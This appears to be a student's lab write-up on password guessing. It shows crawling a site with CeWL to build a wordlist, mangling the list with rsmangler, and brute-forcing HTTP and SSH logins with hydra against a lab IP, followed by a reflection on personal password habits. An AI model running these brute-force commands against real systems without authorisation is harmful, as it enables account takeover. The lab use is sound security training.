## Password Guessing

Password Guessing is achieved by creating wordlists and Dictionaries based on key words from the user. This password list could also be from popular password breaches in the past testing the most common passwords. This works more often than you would think. These tools work by testing combinations of usernames and passwords with different variations made to each.

***

### Pulling data from a site - CEWL

The Custom Wordlist Generator (CEWL) comes included in Kali and crawls websites and creates custom wordlists based on the words it finds.

```bash

--help, -h

sudo cewl  -d 1 <site> -w wordlist.txt

cat wordlist.txt

```

***

### Mangling the wordlist - rsmangler

rsmangler is a tool that takes wordlists and "mangles" them by adding, leet speak, numbers, years, mix case, special characters and various other flags.

```bash

-h

rsmangler --file samwise.small.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output samwise.mangled.txt

```

**Quick-Tip**

to count items in a list

```bash
wc -l <file>
```

***

### Cracking Http and SSH

HTTP: `hydra -l pippin -P pippin.mangled.txt -s 80 -f 10.0.5.21 http-get /secret/`

![image](https://user-images.githubusercontent.com/36571775/155587686-3a625283-2198-494b-b9b1-914a4aba48c9.png)

SSH: `sudo hydra -l fist.last -P <pwlist> -s 22 -f <ip> ssh`

![image](https://user-images.githubusercontent.com/36571775/155588224-68fb7407-c258-46b6-b05c-31b97de34ec5.png)

## Reflection

This lab was super fun! There were not to many issues other than just making sure you have enough time to crack the passwords. Keeping your rsmangler lists small will help with this. In addition, I did run into an issue with rsmangler filling up my disk space on my box and had to reset so be very careful when making wordlists. I look forward too attempting this more on further boxes. When considering my passwords I realize that I use a very predictable scheme for many of my accounts. For anything important I use LastPass and max out most of the settings so I just have jumbled messes. However, for things that are not important id image a password list would be able to crack and i should change them. I will improve these by making them longer and including some extra characters.
